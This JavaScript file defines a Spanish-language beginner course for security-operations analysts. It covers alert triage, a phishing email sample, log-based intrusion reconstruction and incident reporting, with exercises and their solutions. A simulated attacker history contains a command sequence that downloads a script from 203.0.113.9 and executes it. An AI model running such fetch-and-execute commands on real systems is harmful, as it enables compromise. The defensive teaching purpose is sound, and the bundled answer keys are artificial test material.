(function (CR) {
'use strict';
const tipos = { e: 'explica', p: 'predice', a: 'arregla', r: 'reto', s: 'resumen' };
function ficha([tipo, titulo, texto, codigo, dato, salida, extra]) {
  const paso = { tipo: tipos[tipo], titulo, texto: [texto], codigo };
  if (tipo === 'a' || tipo === 'r') {
    Object.assign(paso, extra, { solucion: dato, salidaEsperada: salida, objetivo: texto,
      pistas: [tipo === 'a' ? 'Ejecuta el ejemplo y revisa dónde falla.' : 'Ve por partes: primero filtra las líneas y mira qué sale.'] });
  } else if (tipo === 'p') {
    const posicion = (titulo.length % 3);
    const opciones = dato.slice();
    [opciones[0], opciones[posicion]] = [opciones[posicion], opciones[0]];
    Object.assign(paso, salida, { pregunta: '¿Qué ocurrirá al ejecutar el script?', opciones, correcta: posicion, explicacion: texto });
  } else Object.assign(paso, dato);
  return paso;
}
const alertas = { fs: { 'alertas.log': '09:01 BAJA 10.0.0.4 escaneo-de-puertos\n09:03 ALTA 203.0.113.9 fuerza-bruta\n09:10 MEDIA 10.0.0.7 descarga-grande\n09:12 ALTA 203.0.113.9 acceso-root\n09:20 BAJA 10.0.0.4 ping\n09:31 ALTA 10.0.0.7 archivo-malicioso\n' } };
const pocas = { 'alertas.log': '10:00 BAJA 10.0.0.2 ping\n10:05 ALTA 198.51.100.4 fuerza-bruta\n10:09 MEDIA 10.0.0.2 descarga-grande\n' };
const correo = { fs: { 'correo.eml': 'From: Banco Seguro <soporte@banco-seguro.example.net>\nReply-To: cobros@premios.example.org\nTo: ana@faro.local\nSubject: URGENTE: tu cuenta se cierra hoy\nReceived: from 198.51.100.23\nAuthentication-Results: spf=fail dkim=fail\n\nHola Ana, entra ya o perderás tu cuenta:\nhttp://banco-seguro.example.net.acceso.example.org/entrar\n' } };
const mensaje = spf => 'Received: from 198.51.100.23\nAuthentication-Results: spf=' + spf + '\n';
const buzon = { 'factura.eml': mensaje('fail'), 'premio.eml': mensaje('fail'), 'reunion.eml': mensaje('pass') };
const otroBuzon = { 'aviso.eml': mensaje('pass'), 'clave.eml': mensaje('fail') };
const sospechosos = 'for f in *.eml; do\n  if grep spf=fail "$f" > /dev/null; then\n    echo "$f"\n  fi\ndone';
const accesos = '02:10 FALLO root 203.0.113.9\n02:11 FALLO root 203.0.113.9\n02:12 FALLO admin 203.0.113.9\n02:13 OK admin 203.0.113.9\n08:00 OK ana 10.0.0.4\n';
const otrosAccesos = '04:00 FALLO root 203.0.113.9\n04:30 OK root 203.0.113.9\n05:00 OK ana 10.0.0.4\n';
const tercerAtaque = '04:00 FALLO root 198.51.100.7\n04:01 FALLO root 198.51.100.7\n04:30 OK root 198.51.100.7\n05:00 OK ana 10.0.0.4\n';
const historial = '02:14 admin wget http://203.0.113.9/m.sh\n02:15 admin chmod +x m.sh\n02:16 admin ./m.sh\n08:05 ana ls\n';
const rastro = { fs: { 'auth.log': accesos, 'historial.log': historial } };
const huella = 'f356c0777415b1f0f91ab9e072e470b4b875034a1017f45df21f2a57cfa61d23\n';
const integridad = 'actual=$(sha256sum config.txt | cut -d\' \' -f1)\noriginal=$(cat original.sha256)\nif [ "$actual" = "$original" ]; then\n  echo INTACTO\nelse\n  echo MODIFICADO\nfi';
const escalar = 'n=$(grep -c ALTA alertas.log)\nif [ "$n" -ge 3 ]; then\n  echo ESCALAR\nelse\n  echo VIGILAR\nfi';
const informe = 'ip=$(grep FALLO auth.log | cut -d\' \' -f4 | sort -u)\nhora=$(grep OK auth.log | grep "$ip" | cut -d\' \' -f1)\necho "IP: $ip"\necho "Hora: $hora"\necho "Fallos: $(grep -c FALLO auth.log)"';
const procesos = { procesos: [{ pid: 418, user: 'aprendiz', cpu: 0.1, mem: 0.3, command: 'bash' }, { pid: 733, user: 'admin', cpu: 91.0, mem: 4.2, command: './m.sh' }] };
const datos = [
  ["Triaje de alertas", [
    ["e","La cola de alertas","Un SOC es el equipo que vigila una red y responde a los ataques. Tu turno empieza con esta cola: cada línea trae hora, gravedad, IP y qué ha pasado.","cat alertas.log",alertas],
    ["e","Primero lo grave","No puedes mirarlo todo a la vez. Empieza por las alertas de gravedad ALTA.","grep ALTA alertas.log",alertas],
    ["e","El resumen del turno","Quédate con el campo de la gravedad, ordénalo y cuenta cuántas hay de cada una.","cut -d' ' -f2 alertas.log | sort | uniq -c",alertas],
    ["p","Contar sin mostrar","Con -c, grep no enseña las líneas: solo dice cuántas coinciden.","grep -c ALTA alertas.log",["Solo el número 3","Las tres líneas con ALTA","El número 6, que son todas las líneas"],alertas],
    ["r","Las IP de las alertas graves","Muestra las IP que han causado alertas ALTA, ordenadas y sin repetir.","grep ALTA alertas.log","grep ALTA alertas.log | cut -d' ' -f3 | sort -u","10.0.0.7\n203.0.113.9\n",{...alertas,"casos":[{"fs":pocas,"salida":"198.51.100.4\n"}]}],
    ["r","¿Hay que escalar?","Escribe ESCALAR si hay 3 alertas ALTA o más, y VIGILAR si hay menos.","echo VIGILAR",escalar,"ESCALAR\n",{...alertas,"requiere":["sustitucion","if"],"casos":[{"fs":pocas,"salida":"VIGILAR\n"}]}],
    ["s","Chuleta de triaje","Ordena por gravedad, agrupa por IP y escala lo que no puedas explicar.","grep ALTA alertas.log\ngrep -c ALTA alertas.log\ncut -d' ' -f2 alertas.log | sort | uniq -c\nsort -u",alertas]
  ]],
  ["El correo sospechoso", [
    ["e","Lee el correo sin tocarlo","Ana ha reenviado este correo. Abrirlo como texto es seguro: ves todo lo que trae sin pulsar ningún enlace.","cat correo.eml",correo],
    ["e","Quién dice ser","From es el remitente que se ve. Reply-To es adonde irá tu respuesta. Si no tienen nada que ver, mala señal.","grep -E \"^(From|Reply-To):\" correo.eml",correo],
    ["e","Las pruebas de origen","SPF y DKIM comprueban que el correo sale de quien dice. fail significa que esa comprobación ha fallado.","grep Authentication-Results correo.eml",correo],
    ["p","¿Adónde lleva el enlace?","El dominio de verdad es el final: example.org. Lo de delante solo imita el nombre del banco.","grep http correo.eml | cut -d/ -f3",["banco-seguro.example.net.acceso.example.org","banco-seguro.example.net","entrar"],correo],
    ["r","La IP que lo envió","Muestra solo la dirección IP de la línea que empieza por Received:.","grep Received correo.eml","grep \"^Received:\" correo.eml | cut -d' ' -f3","198.51.100.23\n",{...correo,"casos":[{"fs":{"correo.eml":"Received: from 203.0.113.50\n"},"salida":"203.0.113.50\n"}]}],
    ["r","Revisa todo el buzón","Muestra el nombre de cada archivo .eml que tenga spf=fail.","ls",sospechosos,"factura.eml\npremio.eml\n",{"fs":buzon,"requiere":["for","if"],"casos":[{"fs":otroBuzon,"salida":"clave.eml\n"}]}],
    ["s","Chuleta contra el phishing","Prisas, remitente raro, spf=fail y un enlace que no es lo que parece. Si lo ves: no pulses, avisa y bloquea el remitente.","cat correo.eml\ngrep -E \"^(From|Reply-To):\" correo.eml\ngrep spf= correo.eml\ngrep http correo.eml",correo]
  ]],
  ["Reconstruir el ataque", [
    ["e","Alguien entró de madrugada","auth.log guarda los intentos de acceso. Mira cuáles salieron bien y a qué hora.","grep OK auth.log",rastro],
    ["e","Todo lo que hizo esa IP","Filtra por la IP rara: tres fallos seguidos y después un acierto. Ha adivinado la contraseña.","grep 203.0.113.9 auth.log",rastro],
    ["e","La línea de tiempo","sort puede juntar varios archivos. Como cada línea empieza por la hora, el resultado cuenta la historia en orden.","sort auth.log historial.log",rastro],
    ["p","Después de entrar","Con la cuenta admin descargaron un programa, le dieron permiso y lo ejecutaron: tres órdenes.","grep admin historial.log | wc -l",["3","1","4"],rastro],
    ["r","La hora de la intrusión","Muestra solo la hora a la que la IP 203.0.113.9 consiguió entrar.","grep 203.0.113.9 auth.log","grep OK auth.log | grep 203.0.113.9 | cut -d' ' -f1","02:13\n",{...rastro,"casos":[{"fs":{"auth.log":otrosAccesos},"salida":"04:30\n"}]}],
    ["r","¿Han cambiado la configuración?","original.sha256 guarda la huella de config.txt cuando estaba bien. Escribe INTACTO si la huella actual coincide y MODIFICADO si no.","sha256sum config.txt",integridad,"MODIFICADO\n",{"fs":{"config.txt":"puerto=22\nacceso_root=si\n","original.sha256":huella},"requiere":["sustitucion","if"],"casos":[{"fs":{"config.txt":"puerto=22\nacceso_root=no\n","original.sha256":huella},"salida":"INTACTO\n"}]}],
    ["s","Chuleta de investigación","Busca el primer acceso que salió bien, sigue lo que vino después y comprueba qué archivos cambiaron.","grep OK auth.log\ngrep IP auth.log\nsort auth.log historial.log\nsha256sum config.txt",rastro]
  ]],
  ["Informe del incidente", [
    ["e","Primero guarda las pruebas","El programa del atacante, m.sh, sigue en marcha. Guarda la lista de procesos antes de pedir a un administrador que lo detenga: si se para primero, la prueba se pierde.","ps aux > evidencia.txt\ngrep m.sh evidencia.txt",procesos],
    ["r","Escribe el informe","Saca todo de auth.log y escribe tres líneas: «IP: » con la IP que falló al entrar, «Hora: » con el momento en que lo consiguió y «Fallos: » con cuántos intentos fallidos hubo.","echo \"IP: \"",informe,"IP: 203.0.113.9\nHora: 02:13\nFallos: 3\n",{...rastro,"requiere":["sustitucion"],"casos":[{"fs":{"auth.log":tercerAtaque},"salida":"IP: 198.51.100.7\nHora: 04:30\nFallos: 2\n"}]}],
    ["s","Chuleta de respuesta a incidentes","El orden importa: detectar, guardar pruebas, contener, limpiar, recuperar y anotar lo aprendido.","1. Detectar la alerta\n2. Guardar las pruebas\n3. Contener: bloquear la IP y la cuenta\n4. Limpiar: borrar lo que dejó\n5. Recuperar y cambiar contraseñas\n6. Escribir el informe",{}]
  ]]
];
const frases = [
  'Ordena la cola de alertas y decide cuál atender primero.',
  'Investiga un correo sospechoso sin pulsar nada.',
  'Sigue las huellas en los registros y monta la línea de tiempo.',
  'Guarda las pruebas y cuenta lo que pasó de forma clara.'
];
function temaSocCiber(titulo, pasos, indice) {
  const proyecto = indice === frases.length - 1;
  const necesita = proyecto ? 'Todos los temas anteriores.' :
    indice === 0 ? 'Ningún paso previo.' : datos[indice - 1][0] + '.';
  return { titulo, frase: frases[indice], necesita, proyecto, pasos: pasos.map(ficha) };
}
CR.CursoSocCiber = datos.map(([titulo, pasos], indice) => temaSocCiber(titulo, pasos, indice));
})(globalThis.CR = globalThis.CR || {});
